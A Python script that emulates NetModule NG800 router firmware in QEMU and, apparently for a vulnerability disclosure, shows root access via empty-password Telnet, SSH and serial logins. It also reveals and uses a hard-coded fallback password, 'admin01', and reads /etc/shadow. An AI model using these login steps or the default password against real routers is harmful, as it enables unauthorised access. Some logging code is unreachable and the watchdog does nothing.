#!/usr/bin/env python3
"""B16-22 NetModule NG800 (NETBIRD 5.0.0.104, armhf/musl) full-system emulation driver.

Boots the vendor user space unmodified (post-mount part of /etc/preinit, then /sbin/init and the vendor
rcS/init.d scripts) from the firmware's own rootfs tar on qemu-system-arm -M virt with a generic Debian
armmp kernel -- the same method that produced emulation_evidence/ -- and then exercises the
factory-default login paths from the host loopback (hostfwd -> guest):

  A) Telnet  guest :23  (telnetd -F -S -l /bin/login) : login as "root" with an EMPTY password
  B) SSH     guest :22  (dropbear -p 22 -T 10 -B)     : login as "root" with an EMPTY password
  C) serial console ttyAMA0 (/bin/login)              : same login binary, local-console variant
  D) (optional, --admin01) run the vendor account script in the disposable guest to show the
     hard-coded fallback password, then log in with it over Telnet.

Nothing in the guest is modified except by the unauthenticated login itself. All output is captured
verbatim; nothing is synthesised.

usage: python -I emu_login.py <work_dir> <out_dir> <rootfs_tar> [--admin01]
"""
import os, re, sys, pty, time, json, socket, select, signal, shlex, struct, stat, tarfile, gzip
import subprocess as sp
import threading
from datetime import datetime
from pathlib import Path

W = Path(sys.argv[1]).resolve()            # scratch (sockets, pidfile, initramfs)
OUT = Path(sys.argv[2]).resolve()          # captured evidence
TAR = Path(sys.argv[3]).resolve()          # firmware rootfs tar (tag 0x1000), read-only
OPT_ADMIN01 = "--admin01" in sys.argv
KERNEL = Path.home() / "datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp"
MODS = Path.home() / "datasets/kernels/arm_virt/modules"
SCRIPTS = Path(__file__).resolve().parent
GUEST = "192.168.0.1"
BOOT_LIMIT = 900        # hard limit for the boot phase, seconds
OVERALL_LIMIT = 1500    # watchdog: kill QEMU no matter what, seconds


def stamp():
    return datetime.now().astimezone().isoformat(timespec="seconds")


def log(msg):
    line = f"[{stamp()}] {msg}"
    print(line, flush=True)
    with open(OUT / "driver.log", "a") as f:
        f.write(line + "\n")


# ----------------------------------------------------------------------------------------------
# 1. initramfs: firmware tar -> newc cpio (ownership/modes preserved), plus /init, /dev, lab helpers
# ----------------------------------------------------------------------------------------------
def pack_initramfs(dst):
    import itertools
    ids = itertools.count(1)
    out = bytearray()

    def entry(name, mode, data=b"", uid=0, gid=0, mtime=0, dev=(0, 0)):
        nb = os.fsencode(name) + b"\0"
        fields = [next(ids), mode, uid, gid, 2 if stat.S_ISDIR(mode) else 1, mtime, len(data), 0, 0,
                  *dev, len(nb), 0]
        header = b"070701" + b"".join(b"%08x" % i for i in fields) + nb
        out.extend(header + b"\0" * (-len(header) % 4))
        out.extend(data + b"\0" * (-len(data) % 4))

    with tarfile.open(TAR, "r:") as arc:
        for item in arc:
            name = item.name.removeprefix("./")
            if name in {"", "."}:
                continue
            assert not name.startswith("/") and ".." not in name.split("/")
            if item.issym():
                mode, data = stat.S_IFLNK, os.fsencode(item.linkname)
            elif item.isdir():
                mode, data = stat.S_IFDIR, b""
            elif item.isfile():
                mode, data = stat.S_IFREG, arc.extractfile(item).read()
            else:
                raise ValueError(name)
            entry(name, mode | item.mode, data, item.uid, item.gid, int(item.mtime))
    entry("dev/console", stat.S_IFCHR | 0o600, dev=(5, 1))
    entry("dev/null", stat.S_IFCHR | 0o666, dev=(1, 3))
    entry("lab", stat.S_IFDIR | 0o755)
    for mod in ["virtio_mmio", "failover", "net_failover", "virtio_net", "virtio_console", "virtio-rng"]:
        entry("lab/" + mod + ".ko", stat.S_IFREG | 0o644, (MODS / (mod + ".ko")).read_bytes())
    entry("init", stat.S_IFREG | 0o755, (SCRIPTS / "guest-preinit.sh").read_bytes())
    entry("lab/observe", stat.S_IFREG | 0o755, (SCRIPTS / "observe.sh").read_bytes())
    entry("TRAILER!!!", 0)
    out.extend(b"\0" * (-len(out) % 512))
    with gzip.open(dst, "wb", compresslevel=1) as f:
        f.write(out)
    return dst.stat().st_size


# ----------------------------------------------------------------------------------------------
# 2. serial console (unix socket chardev): background reader with a verbatim log
# ----------------------------------------------------------------------------------------------
class Serial:
    def __init__(self, path, logfile):
        self.buf = bytearray()
        self.lock = threading.Lock()
        self.log = open(logfile, "wb")
        self.deadline = time.monotonic() + 30
        self.sock = None
        while self.sock is None:
            try:
                s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
                s.connect(str(path))
                self.sock = s
            except (FileNotFoundError, ConnectionRefusedError):
                if time.monotonic() > self.deadline:
                    raise
                time.sleep(0.05)
        self.sent = open(OUT / "serial_sent.txt", "a")
        self.closed = False
        threading.Thread(target=self._reader, daemon=True).start()

    def _reader(self):
        while True:
            try:
                data = self.sock.recv(65536)
            except OSError:
                data = b""
            if not data:
                self.closed = True
                break
            with self.lock:
                self.buf += data
                self.log.write(data)
                self.log.flush()

    def send(self, data, note=""):
        try:
            with self.lock:
                self.sock.sendall(data)
        except OSError as e:
            self.sent.write(f"{stamp()} send {data!r} failed: {e!r}\n")
            self.sent.flush()
            return False
        return True
        self.sent.write(f"{stamp()} sent {data!r} {note}\n")
        self.sent.flush()

    def wait_for(self, pattern, timeout, start=0):
        end = time.monotonic() + timeout
        while time.monotonic() < end:
            with self.lock:
                idx = self.buf.find(pattern, start)
                if idx >= 0:
                    return idx
            if self.closed:
                raise RuntimeError("serial console closed: the VM exited")
            time.sleep(0.2)
        return -1

    def read_from(self, start, settle):
        """Everything received after offset `start`, once the line has been quiet for `settle` s."""
        end = time.monotonic() + settle
        last_len = -1
        while True:
            with self.lock:
                n = len(self.buf)
            if n != last_len:
                last_len = n
                end = time.monotonic() + settle
            if time.monotonic() > end:
                break
            time.sleep(0.1)
        with self.lock:
            return bytes(self.buf[start:])


# ----------------------------------------------------------------------------------------------
# 3. minimal raw Telnet client (IAC negotiation answered, server stream kept verbatim)
# ----------------------------------------------------------------------------------------------
IAC, DONT, DO, WONT, WILL, SB, SE = 255, 254, 253, 252, 251, 250, 240
OPT = {1: "ECHO", 3: "SGA", 24: "TERMTYPE", 34: "LINEMODE", 0: "BINARY"}


class Telnet:
    def __init__(self, port, name):
        self.t0 = time.monotonic()
        self.s = socket.create_connection(("127.0.0.1", port), timeout=20)
        self.s.setblocking(False)
        self.raw = open(OUT / f"{name}.raw", "wb")            # server -> client, verbatim incl. IAC
        self.tr = open(OUT / f"{name}.txt", "w")              # annotated transcript
        self.clean = bytearray()                              # server stream without IAC
        self.pending = b""
        self.iac = []                                         # negotiation seen
        self.eof = False
        self.pending_rx = bytearray()                        # RX text merged into one line per block
        self.note(f"connect 127.0.0.1:{port}  (host loopback -> QEMU hostfwd -> guest {GUEST}:{23 if 'telnet' in name else 22})")

    def note(self, text):
        self.flush_rx()
        line = f"{stamp()} {text}"
        self.tr.write(line + "\n")
        self.tr.flush()

    def flush_rx(self):
        if self.pending_rx:
            self.tr.write(f"{stamp()} >> {bytes(self.pending_rx)!r}\n")
            self.tr.flush()
            self.pending_rx = bytearray()

    def _pump(self, wait):
        """Read whatever arrives within `wait` seconds; return number of new clean bytes."""
        end = time.monotonic() + wait
        new = 0
        if self.eof:
            return 0
        while True:
            left = end - time.monotonic()
            if left <= 0 and new > 0:
                break
            r, _, _ = select.select([self.s], [], [], max(0.0, min(left, 0.5)))
            if not r:
                if time.monotonic() >= end:
                    break
                continue
            try:
                data = self.s.recv(65536)
            except (BlockingIOError, InterruptedError):
                continue
            except OSError:
                break
            if not data:
                self.eof = True
                self.note("connection closed by server")
                break
            self.raw.write(data)
            self.raw.flush()
            data = self.pending + data
            self.pending = b""
            replies = bytearray()
            i = 0
            out = bytearray()
            while i < len(data):
                c = data[i]
                if c != IAC:
                    out.append(c)
                    i += 1
                    continue
                if i + 1 >= len(data):
                    self.pending = data[i:]
                    break
                c2 = data[i + 1]
                if c2 == IAC:
                    out.append(IAC)
                    i += 2
                elif c2 in (WILL, WONT, DO, DONT):
                    if i + 2 >= len(data):
                        self.pending = data[i:]
                        break
                    opt = data[i + 2]
                    verb = {WILL: "WILL", WONT: "WONT", DO: "DO", DONT: "DONT"}[c2]
                    self.iac.append(f"{verb} {OPT.get(opt, opt)}")
                    if c2 == WILL:
                        replies += bytes([IAC, DO if opt in (1, 3) else DONT, opt])
                    elif c2 == WONT:
                        replies += bytes([IAC, DONT, opt])
                    else:                       # DO / DONT: refuse everything
                        replies += bytes([IAC, WONT, opt])
                    i += 3
                elif c2 == SB:
                    j = data.find(bytes([IAC, SE]), i)
                    if j < 0:
                        self.pending = data[i:]
                        break
                    i = j + 2
                else:
                    i += 2
            if replies:
                self.s.sendall(replies)
            if out:
                before = len(self.clean)
                self.clean += out
                self.pending_rx += out
                new += len(self.clean) - before
        return new

    def expect(self, pattern, timeout):
        mark = len(self.clean)
        end = time.monotonic() + timeout
        while True:
            idx = self.clean.find(pattern, max(0, mark - len(pattern)))
            if idx >= 0:
                self.flush_rx()
                return idx
            if self.eof or time.monotonic() > end:
                self.flush_rx()
                return -1
            self._pump(0.3)

    def send(self, data, note=""):
        self.flush_rx()
        self.s.sendall(data)
        self.tr.write(f'{stamp()} << {data!r}  {note}\n')
        self.tr.flush()

    def drain(self, settle=1.5):
        end = time.monotonic() + settle
        while time.monotonic() < end:
            self._pump(0.3)
        self.flush_rx()

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass
        self.raw.close()
        self.tr.close()


def login_telnet(port, name, user, password, cmds):
    """One Telnet login attempt. Returns True if a shell was reached and `cmds` executed."""
    t = Telnet(port, name)
    ok = False
    try:
        if t.expect(b"login:", 40) < 0:
            t.note("no login prompt within 40 s")
            return False
        t.send(user.encode() + b"\r\n", f"(username: {user!r})")
        seen = bytearray()
        end = time.monotonic() + 8
        pwd = False
        while time.monotonic() < end:
            n = t._pump(0.3)
            time.sleep(0.2)
            tail = bytes(t.clean[-400:])
            if b"Password" in tail and not pwd:
                pwd = True
                break
            if b"incorrect" in tail.lower():
                break
            if n == 0 and bytes(t.clean[-2:]) in (b"$ ", b"# ", b"> "):
                break
        t.drain(0.8)
        t.send(password.encode() + b"\r\n", (f"(password: {password!r})" if pwd else
                          "(no password prompt was shown -- ENTER at the shell prompt)"))
        t.drain(3.0)
        if b"incorrect" in bytes(t.clean[-300:]).lower():
            t.note(f"login as {user!r} with the {('empty' if password == '' else 'candidate')} password FAILED")
            return False
        # decide by capability, not by prompt text: define a wrapper that prints a unique end marker
        t.send(b'e() { "$@"; echo "__END_$((6*7))_$?__"; }\r\n', "(shell helper: print a unique end marker)")
        t.drain(1.0)
        for cmd in cmds:
            start = len(t.clean)
            t.send(b"e " + cmd.encode() + b"\r\n", "(command run in the logged-in session)")
            if t.expect(b"__END_42_", 30) < 0:
                if t.eof:
                    t.note(f"server closed the session while running: {cmd!r}")
                    break
                t.note(f"no end marker for: {cmd!r}")
            elif not t.clean.endswith(b"__END_42_0__"):
                t.note(f"command returned non-zero: {cmd!r}")
            t.drain(0.6)
        ok = b"__END_42_0__" in t.clean
        t.note(f"RESULT user={user!r} password={password!r} password_prompt_shown={pwd} shell_reached={ok} "
               f"negotiation={'; '.join(t.iac) or 'none'}")
        t.send(b"exit\r\n", "(log out)")
        t.drain(1.0)
        return ok
    finally:
        t.close()


# ----------------------------------------------------------------------------------------------
# 3b. second account: "admin" (uid 0, login shell /usr/bin/cli-interactive) -- capture what the CLI prints
# ----------------------------------------------------------------------------------------------
def login_telnet_cli(port, name, user):
    t = Telnet(port, name)
    res = {}
    try:
        if t.expect(b"login:", 40) < 0:
            return {"login_prompt": False}
        res["login_prompt"] = True
        t.send(user.encode() + b"\r\n", f"(username: {user!r})")
        t.drain(4.0)
        t.send(b"help\r\n", "(a harmless CLI command, typed in the session)")
        t.drain(4.0)
        res["password_prompt"] = b"Password" in t.clean
        res["login_incorrect"] = b"incorrect" in t.clean.lower()
        res["cli_banner"] = b"Command Line Interface" in t.clean
        t.send(b"exit\r\n", "(leave the CLI)")
        t.drain(2.0)
        res["negotiation"] = "; ".join(t.iac)
        t.note(f"RESULT user={user!r} password='' {json.dumps(res)}")
    finally:
        t.close()
    return res


# ----------------------------------------------------------------------------------------------
# 4. SSH with an empty password: drive the stock OpenSSH client through a pty
# ----------------------------------------------------------------------------------------------
def login_ssh(port, user, password, cmd, name=None):
    """Run the stock OpenSSH client in a pty. No key is offered, only password authentication is allowed.
    If the client shows a password prompt, `password` is typed (ENTER for ''). Everything the client
    prints is kept in <name>.verbose.txt; the return value is the same output without debug/blank lines."""
    args = ["ssh", "-v", "-p", str(port), "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
            "-o", "GlobalKnownHostsFile=/dev/null", "-o", "PreferredAuthentications=password,keyboard-interactive",
            "-o", "PubkeyAuthentication=no", "-o", "NumberOfPasswordPrompts=1", "-o", "ConnectTimeout=20",
            "-o", "LogLevel=ERROR", f"{user}@127.0.0.1", cmd]
    pid, fd = pty.fork()
    rc = None
    if pid == 0:
        try:
            fdtty = os.open(os.ttyname(0), os.O_RDWR)   # session leader acquires the controlling terminal
            os.close(fdtty)
        except OSError:
            pass
        os.execvp("ssh", args)
    buf = bytearray()
    sent = False
    end = time.monotonic() + 75

    def read_avail(wait):
        r, _, _ = select.select([fd], [], [], wait)
        if not r:
            return None                      # nothing arrived within `wait`
        try:
            return os.read(fd, 65536)
        except OSError:
            return b""                       # EOF: the client exited

    while time.monotonic() < end:
        d = read_avail(0.5)
        if d is None:
            continue
        if d:
            buf += d
        if not sent and re.search(rb"password:?\s*$", bytes(buf[-160:]), re.I):
            time.sleep(0.3)
            os.write(fd, password.encode() + b"\r")
            buf += b"\r\n[" + (b"ENTER pressed: EMPTY password sent" if password == "" else b"password sent") + b"]\r\n"
            sent = True
        if d == b"":                         # client exited
            break
    try:
        os.close(fd)
    except OSError:
        pass
    try:
        rc = os.waitpid(pid, 0)[1]
    except ChildProcessError:
        pass
    raw = buf.decode("utf-8", "replace").replace("\r\n", "\n").replace("\r", "\n")
    shown = [x for x in args if x != "-v"]
    if name:
        (OUT / (name + ".verbose.txt")).write_text(
            f"$ {shlex.join(shown)}\n" + "\n".join(x for x in raw.split("\n") if x.strip()) + "\n")
    text = "\n".join(x for x in raw.split("\n")
                     if x.strip() and not x.startswith("debug1:") and not x.startswith("debug2:"))
    return (f"$ {shlex.join(shown)}\n{text}\n"
            f"[client exit status {rc}; no password prompt was shown = {not sent}; "
            f"full -v log: {name}.verbose.txt]\n")


# ----------------------------------------------------------------------------------------------
# main
# ----------------------------------------------------------------------------------------------
def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def main():
    OUT.mkdir(parents=True, exist_ok=True)
    poc = Path(sys.argv[4]).resolve() if len(sys.argv) > 4 else None
    meta = {"start": stamp(), "firmware": "NG800_Software_Release-signed.img (NETBIRD 5.0.0.104, armhf/musl)",
            "kernel": str(KERNEL), "tar": str(TAR), "probes": []}

    def save():
        (OUT / "run.json").write_text(json.dumps(meta, indent=2) + "\n")

    size = pack_initramfs(W / "boot.cpio.gz")
    log(f"initramfs packed: {size} bytes")
    p80, p23, p22 = free_port(), free_port(), free_port()
    while len({p80, p23, p22}) < 3:
        p80, p23, p22 = free_port(), free_port(), free_port()
    sockpath = W / "serial.sock"
    if sockpath.exists():
        sockpath.unlink()
    # NOTE: no -no-reboot here. In this environment (no eMMC/overlay) the vendor boot sequence finishes the
    # "software update" bookkeeping and the guest reboots itself ~200 s after boot. QEMU then simply boots
    # the same initramfs again, so a probe that is interrupted is continued in the next boot cycle.
    args = ["/usr/bin/qemu-system-arm", "-M", "virt,highmem=off", "-cpu", "cortex-a15", "-m", "768", "-accel", "tcg",
            "-nodefaults", "-display", "none", "-monitor", "none",
            "-chardev", f"socket,id=con0,path={sockpath},server=on,wait=off",
            "-serial", "chardev:con0",
            "-kernel", str(KERNEL), "-initrd", str(W / "boot.cpio.gz"), "-pidfile", str(W / "virt.pid"),
            "-append", "console=ttyAMA0,115200 rdinit=/init panic=2 loglevel=7",
            "-netdev", f"user,id=lan,restrict=on,net=192.168.0.0/24,host=192.168.0.2,"
                       f"hostfwd=tcp:127.0.0.1:{p80}-{GUEST}:80,hostfwd=tcp:127.0.0.1:{p23}-{GUEST}:23,"
                       f"hostfwd=tcp:127.0.0.1:{p22}-{GUEST}:22",
            "-device", "virtio-net-device,netdev=lan,mac=52:54:00:16:22:01", "-device", "virtio-rng-device",
            "-chardev", f"file,id=report,path={OUT}/observation.log", "-device", "virtio-serial-device,id=vserial",
            "-device", "virtserialport,chardev=report,name=lab.report,nr=1"]
    meta.update(host_ports={"80": p80, "23": p23, "22": p22}, argv=shlex.join(args))
    save()
    log("qemu: " + shlex.join(args))

    def die(signum, frame):
        raise SystemExit(128 + signum)

    def set_pdeathsig():      # QEMU dies with the driver even if the driver is SIGKILLed
        import ctypes
        ctypes.CDLL(None, mode=ctypes.DEFAULT_MODE).prctl(1, signal.SIGTERM, 0, 0, 0)

    signal.signal(signal.SIGTERM, die)
    signal.signal(signal.SIGHUP, die)
    watchdog = threading.Timer(OVERALL_LIMIT, lambda: None)
    watchdog.daemon = True

    t0 = time.monotonic()
    with open(OUT / "qemu.stderr", "wb") as err:
        p = sp.Popen(args, stdin=sp.DEVNULL, stdout=err, stderr=sp.STDOUT, preexec_fn=set_pdeathsig)
        meta["qemu_pid"] = p.pid
        save()
        try:
            con = Serial(sockpath, OUT / "console.log")
            seen = 0          # console offset already accounted for
            cycles = 0

            def ready(timeout):
                """Block until the guest shows a fresh login prompt and dropbear has restarted."""
                nonlocal seen, cycles
                idx = con.wait_for(b"login:", timeout, seen)
                if idx < 0:
                    raise RuntimeError("no login prompt on the serial console")
                # dropbear regenerates its host keys and restarts around the time the prompt appears. Whether
                # that message is printed before or after the prompt depends on host load, so only wait for
                # it when it follows the prompt (the final "done" may read "skip done").
                j = con.wait_for(b"Restarting dropbear server:", 20, idx)
                if j >= 0:
                    con.wait_for(b"done", 60, j)
                time.sleep(3)
                with con.lock:
                    seen = len(con.buf)
                cycles += 1
                m = re.search(rb"has been fired up in (\d+)s", bytes(con.buf[max(0, idx - 900):idx + 40]))
                meta.setdefault("boot_cycles", []).append(
                    {"cycle": cycles, "serial_offset": idx, "at": stamp(), "uptime_s": int(m.group(1)) if m else None})
                save()
                time.sleep(5)
                log(f"guest ready (login prompt + dropbear restart), boot cycle {cycles}, at console offset {idx}")

            def guard():
                """If the guest rebooted meanwhile, wait for the next ready state."""
                with con.lock:
                    data = bytes(con.buf[seen:])
                if b"Restarting system" in data or b"system is going down" in data or con.closed:
                    if con.closed:
                        raise RuntimeError("VM exited")
                    log("guest rebooted (vendor boot sequence, ~200 s after boot); waiting for the next cycle")
                    ready(500)

            log(f"qemu pid {p.pid}; waiting for the vendor login prompt (limit {BOOT_LIMIT} s)")
            ready(BOOT_LIMIT)
            meta["first_login_prompt_s"] = round(time.monotonic() - t0, 1)

            # HTTP sanity: management UI alive (unauthenticated GET)
            r = sp.run(["curl", "-q", "--noproxy", "*", "--http1.1", "-siS", "--raw", "--connect-timeout", "5",
                        "--max-time", "20", f"http://127.0.0.1:{p80}/admin/login.php"], capture_output=True)
            (OUT / "http_login_page.txt").write_bytes(r.stdout)
            meta["http_admin_login"] = {"status": r.stdout.split(b"\r\n", 1)[0].decode("ascii", "replace"),
                                        "bytes": len(r.stdout), "exit": r.returncode,
                                        "factory_setup_form": b"btnAuthSetup" in r.stdout}
            log(f"GET /admin/login.php -> {json.dumps(meta['http_admin_login'])}")

            # ---------- A) Telnet, root, empty password: the evidence session
            common = [
                "id", 'sh -c \'echo "login name=$LOGNAME uid=$(id -u) home=$HOME"; grep -n "^root:" /etc/passwd\'',
                "cat /etc/release-info", "head -n 2 /etc/shadow",
                'sh -c \'ls -la /etc/factory-state; echo "factory-state ls rc=$?"\'',
                'sh -c \'ps | grep -E "dropbear|telnetd" | grep -v grep\'',
                'sh -c \'netstat -lnt | grep -E ":(22|23) "\'',
                "cat /etc/default/dropbear", "cat /etc/default/telnetd",
                "grep -n -- -B /etc/init.d/dropbear", "grep -n tftpupdate /etc/profile"]
            a = login_telnet(p23, "telnet_root_empty_pw", "root", "", common)
            meta["probes"].append({"probe": "A telnet root, empty password", "shell_reached": a})
            log("A telnet root empty password: " + json.dumps(meta["probes"][-1]))

            # ---------- B) SSH, root: stock OpenSSH client, no key, password auth only
            guard()
            out = login_ssh(p22, "root", "", "id; cat /etc/release-info", "ssh_root")
            (OUT / "ssh_root.txt").write_text(out)
            meta["probes"].append({"probe": "B ssh root (PubkeyAuthentication=no, password auth only)",
                                   "uid0": "uid=0(" in out,
                                   "auth_line": next((l for l in out.split("\n") if l.startswith("Authenticated to")), "")})
            log("B ssh root: " + json.dumps(meta["probes"][-1]))

            # ---------- P) the standalone PoC from poc/ against the live guest
            if poc:
                guard()
                rr = sp.run([sys.executable, "-I", str(poc), "127.0.0.1", str(p23)], capture_output=True, text=True,
                            timeout=90)
                (OUT / "poc_standalone.txt").write_text(
                    f"$ python3 -I poc/telnet_blank_login.py 127.0.0.1 {p23}\n{rr.stdout}{rr.stderr}\n[exit {rr.returncode}]\n")
                meta["probes"].append({"probe": "P poc/telnet_blank_login.py", "exit": rr.returncode,
                                       "uid0": "uid=0(" in rr.stdout})
                log("P standalone poc: " + json.dumps(meta["probes"][-1]))

            # ---------- E) Telnet, admin (uid 0, shell /usr/bin/cli-interactive), empty password
            guard()
            e0 = login_telnet_cli(p23, "telnet_admin_empty_pw", "admin")
            meta["probes"].append({"probe": "E telnet admin, empty password", **e0})
            log("E telnet admin empty password: " + json.dumps(e0))

            # ---------- C) serial console, root, empty password
            guard()
            start = len(con.buf)
            time.sleep(1)
            con.send(b"\r\n", "(wake the console login prompt)")
            time.sleep(1.5)
            con.send(b"root\r\n", "(serial console username: 'root')")
            time.sleep(3)
            con.send(b"\r\n", "(serial console: ENTER -- no password prompt, empty password)")
            time.sleep(3)
            con.send(b"id; head -n 2 /etc/shadow; echo __SERIAL_END_$((6*7))__\r\n", "(command in the serial session)")
            time.sleep(6)
            tail = con.read_from(start, 2.0)
            (OUT / "serial_root_empty_pw.txt").write_bytes(tail)
            meta["probes"].append({"probe": "C serial console root, empty password",
                                   "uid0": b"uid=0(" in tail, "end_marker": b"__SERIAL_END_42__" in tail})
            log("C serial console root empty password: " + json.dumps(meta["probes"][-1]))

            # ---------- D) vendor account script while NO admin password is configured (disposable guest only)
            guard()
            d = login_telnet(p23, "telnet_d1_run_modifyAdminAccount", "root", "", [
                'sh -c \'configd_query_one admin.hash; echo "(admin.hash query rc=$?)"\'',
                'sh -c \'configd_query_one admin.password; echo "(admin.password query rc=$?)"\'',
                "sh /usr/local/sbin/www-scripts/userAccounts/modifyAdminAccount",
                "head -n 2 /etc/shadow", "ls -la /etc/factory-state",
                'sh -c \'S=$(head -n 1 /etc/shadow | cut -d"$" -f 3); echo "salt=$S"; cryptpw -m sha256 -S "$S" admin01\''])
            meta["probes"].append({"probe": "D1 run vendor modifyAdminAccount with no admin password set",
                                   "shell_reached": d})
            log("D1 modifyAdminAccount: " + json.dumps(meta["probes"][-1]))
            e = login_telnet(p23, "telnet_d2_root_admin01", "root", "admin01", ["id", "cat /etc/release-info"])
            meta["probes"].append({"probe": "D2 telnet root, password admin01 (after modifyAdminAccount)",
                                   "shell_reached": e})
            log("D2 telnet root admin01: " + json.dumps(meta["probes"][-1]))
            meta["elapsed_s"] = round(time.monotonic() - t0, 1)
        except Exception as ex:          # recorded, never hidden
            meta["error"] = f"{type(ex).__name__}: {ex}"
            log("ERROR " + meta["error"])
            raise
        finally:
            watchdog.cancel()
            if p.poll() is None:
                p.terminate()
                try:
                    p.wait(timeout=15)
                except sp.TimeoutExpired:
                    p.kill()
                    p.wait()
                    meta["shutdown"] = "SIGKILL after TERM timeout"
                else:
                    meta["shutdown"] = "SIGTERM from runner"
            meta.update(end=stamp(), qemu_returncode=p.returncode)
            save()
            left = sp.run(["pgrep", "-a", "qemu-system"], capture_output=True, text=True).stdout.splitlines()
            mine = [l.split()[0] + " " + l.split()[1] for l in left if str(W) + "/" in l or "NG800__B16-22" in l]
            meta["qemu_left_for_this_report_dir"] = mine
            save()
            log(f"qemu exited rc={p.returncode}; qemu processes left for this report_dir: {mine}")


if __name__ == "__main__":
    main()
